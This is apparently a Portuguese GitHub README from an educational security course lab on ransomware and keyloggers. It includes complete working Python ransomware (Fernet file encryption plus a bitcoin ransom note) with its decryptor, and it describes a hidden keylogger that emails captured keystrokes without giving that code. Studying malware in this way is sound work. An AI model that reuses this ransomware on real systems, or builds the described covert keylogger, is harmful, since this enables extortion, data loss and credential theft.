# Laboratório de Ransomware e Keylogger com Python

## Sobre o projeto

Este repositório reúne as atividades práticas desenvolvidas durante o desafio da [DIO](https://www.dio.me/), com foco no estudo de Ransomware e Keylogger utilizando Python.

O objetivo é compreender, em ambiente controlado e educacional, como essas ameaças funcionam, quais recursos utilizam e quais riscos representam para a segurança da informação.

Os testes são realizados com arquivos fictícios e sem importância, exclusivamente para fins de aprendizado.

## Objetivos

- Compreender o funcionamento de um Ransomware.
- Conhecer o processo de criptografia e descriptografia de arquivos.
- Entender o funcionamento de um Keylogger.
- Conhecer bibliotecas Python utilizadas nesses experimentos.
- Identificar riscos relacionados à captura e ao envio de informações.
- Estudar medidas de prevenção e defesa.

## Ambiente utilizado

- **Sistema operacional:** Windows 11
- **Linguagem:** Python
- **Editor de código:** Visual Studio Code
- **Bibliotecas:** Cryptography e Pynput

---

# 1. Ransomware

## Aula 1 — Construindo nosso ambiente

Foi criada uma pasta principal chamada `Malware`.

Dentro dela, foi criada a pasta `test_files`, contendo dois arquivos fictícios utilizados nos testes:

- `senhas.txt`: arquivo com algumas senhas de exemplo.
- `dados_confidenciais.txt`: arquivo com informações fictícias, representando dados de uma possível vítima.

Estrutura inicial:

```text
Malware/
└── test_files/
    ├── senhas.txt
    └── dados_confidenciais.txt
```

## Aula 2 — Criando as funções do Ransomware

Foi criado o arquivo `ransomware.py`, responsável por simular o processo de criptografia dos arquivos de teste.

O código utiliza a biblioteca `cryptography`, por meio do módulo `Fernet`, para realizar a criptografia.

### Código utilizado

```python
from cryptography.fernet import Fernet
import os

# 1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

# 2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

# 3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# 4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

# 5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados! \n")
        f.write("Envie 1 bitcoin para o endereço X e envia o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados!\n")

# 6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")

    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)

    criar_mensagem_resgate()
    print("Ransomware executado! Arquivos criptografados!")

if __name__ == "__main__":
    main()
```

### Entendendo o código

- `gerar_chave()`: cria uma chave de criptografia e salva no arquivo `chave.key`.
- `carregar_chave()`: carrega a chave armazenada.
- `criptografar_arquivo()`: realiza a criptografia do conteúdo de um arquivo.
- `encontrar_arquivos()`: percorre o diretório `test_files` e identifica os arquivos que serão utilizados no teste.
- `criar_mensagem_resgate()`: cria um arquivo de texto com uma mensagem fictícia de resgate.
- `main()`: coordena a execução das funções.

## Aula 3 — Executando o script e criptografando os arquivos

Após a criação do script, foi realizada a execução para testar a criptografia dos arquivos.

Comando utilizado:

```powershell
python .\ransomware.py
```

Durante a execução, o programa:

1. Gera uma chave de criptografia.
2. Salva a chave no arquivo `chave.key`.
3. Localiza os arquivos dentro de `test_files`.
4. Criptografa os arquivos encontrados.
5. Cria o arquivo `LEIA ISSO.txt` com a mensagem fictícia de resgate.

### Resultado observado

Após a execução:

- O arquivo `chave.key` foi criado.
- Os arquivos `senhas.txt` e `dados_confidenciais.txt` ficaram criptografados.
- O arquivo `LEIA ISSO.txt` foi criado.

Estrutura após a execução:

```text
Malware/
├── test_files/
│   ├── senhas.txt
│   └── dados_confidenciais.txt
├── ransomware.py
├── chave.key
└── LEIA ISSO.txt
```

## Aula 4 — Descriptografando os arquivos

Nesta etapa, foi criado o arquivo `descriptografar.py`, responsável por recuperar os arquivos utilizando a chave gerada anteriormente.

### Código utilizado

```python
from cryptography.fernet import Fernet
import os

def carregar_chave():
    return open("chave.key", "rb").read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)

    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")

    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)

    print("Arquivos restaurados com sucesso")

if __name__ == "__main__":
    main()
```

### Entendendo o código

- `carregar_chave()`: carrega a chave de criptografia armazenada em `chave.key`.
- `descriptografar_arquivo()`: utiliza a chave para recuperar o conteúdo original dos arquivos.
- `encontrar_arquivos()`: percorre o diretório `test_files` para localizar os arquivos.
- `main()`: executa o processo de recuperação dos arquivos.

### Executando a descriptografia

Comando utilizado:

```powershell
python .\descriptografar.py
```

A descriptografia utiliza a mesma chave que foi gerada durante a criptografia.

### Resultado esperado

```text
Arquivos restaurados com sucesso
```

Com a chave correta, os arquivos criptografados podem ser restaurados ao conteúdo original.

### Cuidados importantes

- A chave `chave.key` deve ser preservada.
- É necessário utilizar a mesma chave empregada na criptografia.
- A perda da chave pode impedir a recuperação dos arquivos.
- Os testes devem ser realizados somente com arquivos fictícios ou cópias.

### Conclusão da etapa

A etapa de Ransomware permitiu compreender, na prática, o funcionamento básico da criptografia de arquivos, a geração e o armazenamento de uma chave e o processo de recuperação dos dados.

---

# 2. Keylogger

## Aula 1 — Conhecendo o Keylogger

Nesta aula, foi iniciada a etapa de estudo sobre Keylogger.

Um Keylogger é um tipo de programa capaz de registrar as teclas pressionadas em um teclado. Dependendo de sua implementação, pode ser utilizado para monitoramento autorizado ou de maneira maliciosa para capturar informações privadas.

Foi criada uma pasta chamada `keylogger` para organizar os arquivos desta etapa.

## Aula 2 — Preparando o ambiente e instalando a biblioteca

O desenvolvimento será realizado utilizando o Visual Studio Code (VS Code).

Para trabalhar com captura de eventos do teclado, foi apresentada a biblioteca Python `pynput`.

### Instalação

Com o terminal aberto no VS Code, foi utilizado o comando:

```bash
pip install pynput
```

A biblioteca `pynput` permite trabalhar com eventos de teclado e mouse por meio do Python.

## Aula 3 — Criando nosso Keylogger

Dentro da pasta `keylogger`, foi criado o arquivo:

```text
keylogger.py
```

Na aula, foi apresentado um código utilizando `pynput.keyboard` para acompanhar eventos de teclado e registrar as teclas em um arquivo chamado `log.txt`.

### Funcionamento apresentado

O código da aula utiliza os seguintes recursos:

- `from pynput import keyboard`: importa o módulo de teclado da biblioteca.
- `IGNORAR`: define teclas modificadoras que não serão registradas individualmente.
- `on_press(key)`: função chamada quando uma tecla é pressionada.
- `key.char`: permite identificar teclas comuns, como letras, números e símbolos.
- `keyboard.Key.space`: identifica a barra de espaço.
- `keyboard.Key.enter`: identifica a tecla Enter.
- `keyboard.Key.tab`: identifica a tecla Tab.
- `keyboard.Key.backspace`: identifica a tecla Backspace.
- `keyboard.Key.esc`: identifica a tecla Esc.
- `log.txt`: arquivo utilizado no exemplo para armazenar os registros.
- `keyboard.Listener`: mecanismo apresentado para acompanhar eventos do teclado.

### Observação sobre segurança

O exemplo apresentado na aula utiliza um listener que pode acompanhar eventos do teclado fora de uma janela específica. Esse comportamento pode registrar informações sensíveis, como senhas, mensagens e dados pessoais.

Por esse motivo, a implementação deve ser estudada apenas em ambiente próprio e autorizado. Para demonstrações práticas neste repositório, a alternativa segura é limitar a captura a uma janela própria, informar claramente quando o registro estiver ativo e não transmitir os dados para terceiros.

## Aula 4 — Executando o arquivo keylogger.py

Nesta aula, foi apresentada a execução do arquivo `keylogger.py` pelo terminal do Visual Studio Code.

### Comando apresentado na aula

```powershell
python .\keylogger.py
```

Após iniciar o programa, o listener passa a acompanhar os eventos do teclado. No funcionamento apresentado pelo curso, as teclas digitadas são registradas no arquivo `log.txt`.

### Arquivo de registro

O arquivo `log.txt` é utilizado para armazenar os registros das teclas capturadas pelo programa.

### Funcionamento apresentado

1. O script é iniciado pelo terminal.
2. O listener acompanha os eventos do teclado.
3. As teclas são processadas pela função responsável pelo evento de pressionamento.
4. Os registros são direcionados ao arquivo `log.txt`.

### Observação de segurança

A captura global do teclado pode registrar dados privados, incluindo senhas e mensagens digitadas em outros programas. Por isso, não se deve utilizar esse tipo de captura em computadores ou sessões de outras pessoas.

Para testes práticos neste projeto, recomenda-se utilizar uma demonstração visível e restrita a uma janela própria, com autorização explícita e sem coleta de informações de outros aplicativos.

## Aula 5 — Tornando o Keylogger invisível para o usuário

Nesta aula, foi apresentado o conceito de execução de scripts Python com a extensão `.pyw` no Windows.

Diferentemente dos arquivos `.py`, os arquivos `.pyw` são associados ao interpretador Python sem a abertura automática de uma janela de console.

### Diferença entre as extensões

- `.py`: normalmente executado com uma janela de console quando iniciado pelo interpretador Python.
- `.pyw`: permite executar scripts Python sem exibir a janela de console.

### Objetivo apresentado na aula

A proposta do conteúdo é demonstrar como a ausência da janela de terminal pode dificultar a percepção da execução de um programa.

É importante destacar que a extensão `.pyw` não torna um programa completamente invisível. O processo continua em execução e pode ser identificado por ferramentas de monitoramento do sistema.

### Aspectos de segurança

Quando esse recurso é combinado com a captura global de teclas, pode dificultar que o usuário perceba que suas informações estão sendo registradas.

Por esse motivo, a execução oculta de um Keylogger não será utilizada como procedimento prático neste projeto. O estudo será direcionado à compreensão do conceito, à identificação de comportamentos suspeitos e à criação de demonstrações transparentes e autorizadas.

## Aula 6 — Enviando dados capturados remotamente ao atacante

Nesta aula, foi apresentado o conceito de envio remoto de informações coletadas por um Keylogger.

A proposta do conteúdo é demonstrar como os registros capturados podem ser enviados para um endereço de e-mail, permitindo que outra pessoa receba os dados remotamente.

### Conceito de exfiltração de dados

A exfiltração de dados consiste na transferência de informações de um dispositivo para outro local, geralmente por meio de uma conexão de rede.

Em um cenário malicioso, um Keylogger pode combinar a captura de teclas com o envio remoto dos registros, aumentando os riscos para a privacidade e a segurança da vítima.

## Aula 7 — Exportando dados em ambiente controlado

Nesta aula, foi apresentado um exemplo de integração entre Python e serviços de e-mail para demonstrar o envio de informações.

Foi criado o arquivo:

```text
keylogger_email.py
```

A proposta apresentada utiliza recursos de comunicação SMTP e agendamento de tarefas para organizar o envio periódico de mensagens.

### Bibliotecas e recursos apresentados

- `pynput.keyboard`: biblioteca utilizada nas aulas anteriores para trabalhar com eventos do teclado.
- `smtplib`: módulo da biblioteca padrão do Python utilizado para comunicação com servidores SMTP.
- `email.mime.text.MIMEText`: permite criar o conteúdo textual de uma mensagem de e-mail.
- `threading.Timer`: permite agendar a execução de uma função após determinado intervalo.
- `log`: variável utilizada no exemplo para armazenar temporariamente os registros.

### Funcionamento conceitual

O exemplo apresentado no curso combina as seguintes etapas:

1. Armazenamento temporário de informações em uma variável.
2. Preparação de uma mensagem de e-mail.
3. Configuração de um servidor SMTP.
4. Autenticação no serviço de e-mail.
5. Envio da mensagem.
6. Agendamento de novos envios periódicos.

O intervalo de envio apresentado na aula é de 60 segundos.

### Instalação e observação técnica

A aula apresenta o comando:

```bash
pip install secure-smtplib
```

Entretanto, o módulo `smtplib` já faz parte da biblioteca padrão do Python. Em uma instalação normal do Python, não é necessário instalar um pacote externo para importar esse módulo.

### Cuidados com credenciais

O exemplo didático apresenta campos de configuração para endereço de origem, destinatário e senha.

Credenciais reais não devem ser inseridas diretamente em arquivos publicados no GitHub. Senhas, tokens e outros dados de autenticação devem permanecer protegidos e fora do controle de versão.

Também é importante lembrar que o envio automático de registros de um Keylogger pode transmitir informações privadas, como senhas e mensagens. Por isso, este projeto não implementa o envio clandestino de dados capturados.

### Alternativa segura para demonstração

Para estudar o funcionamento do envio de e-mails, é possível utilizar uma mensagem fictícia escrita manualmente pelo próprio participante e enviá-la para uma conta de teste autorizada.

Assim, é possível compreender SMTP, autenticação, estrutura de mensagens e agendamento sem capturar ou transmitir informações digitadas em outros aplicativos.

---

# 3. Medidas de prevenção e defesa

Algumas medidas importantes para reduzir os riscos relacionados a Ransomware e Keylogger:

- Manter o sistema operacional e os programas atualizados.
- Utilizar antivírus e ferramentas de proteção confiáveis.
- Evitar executar arquivos de origem desconhecida.
- Não abrir links e anexos suspeitos.
- Utilizar senhas fortes e autenticação multifator.
- Realizar backups periódicos dos arquivos importantes.
- Manter cópias de segurança desconectadas do computador.
- Monitorar programas desconhecidos e comportamentos suspeitos.
- Evitar instalar bibliotecas e programas de fontes não confiáveis.
- Verificar processos em execução e programas que iniciam automaticamente com o Windows.
- Não armazenar senhas ou tokens diretamente em códigos publicados.
- Observar conexões de rede e envios de dados inesperados.

# 4. Conclusão

O projeto apresenta atividades práticas para compreender o funcionamento de duas ameaças conhecidas no campo da segurança da informação: Ransomware e Keylogger.

Na primeira etapa, foi possível estudar a criptografia e a recuperação de arquivos utilizando Python e a biblioteca Cryptography.

Na segunda etapa, foi iniciada a exploração dos conceitos de Keylogger e da biblioteca Pynput, observando como eventos de teclado podem ser identificados, como a execução de scripts Python pode ocorrer sem uma janela de console e quais riscos estão associados à captura e ao envio remoto de informações.

O projeto tem finalidade exclusivamente educacional e busca ampliar o conhecimento sobre segurança da informação, funcionamento de ameaças digitais e medidas de prevenção.

# 5. Referências

- [DIO — Digital Innovation One](https://www.dio.me/)
- [Documentação oficial do Python](https://docs.python.org/3/)
- [Documentação da biblioteca Cryptography](https://cryptography.io/en/latest/)
- [Documentação do Fernet](https://cryptography.io/en/latest/fernet/)
- [Documentação da biblioteca Pynput](https://pynput.readthedocs.io/en/latest/)
- [Documentação do módulo smtplib](https://docs.python.org/3/library/smtplib.html)
- [Documentação do módulo email](https://docs.python.org/3/library/email.html)
- [Documentação do módulo threading](https://docs.python.org/3/library/threading.html)
